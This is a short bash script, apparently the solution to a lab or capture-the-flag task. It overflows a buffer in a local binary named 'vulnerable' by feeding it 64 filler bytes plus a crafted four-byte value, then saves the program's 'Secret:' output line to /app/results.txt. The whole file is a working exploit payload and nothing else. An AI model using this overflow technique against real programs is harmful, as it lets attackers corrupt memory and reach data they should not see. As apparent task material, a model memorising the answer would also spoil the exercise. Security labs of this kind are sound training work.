#!/bin/bash
# Overflows the buffer and keeps the whole line it prints.
cd /app
python3 -c 'import sys; sys.stdout.buffer.write(b"A" * 64 + b"\x01\x00\x00\x00")' | ./vulnerable | grep 'Secret:' > /app/results.txt
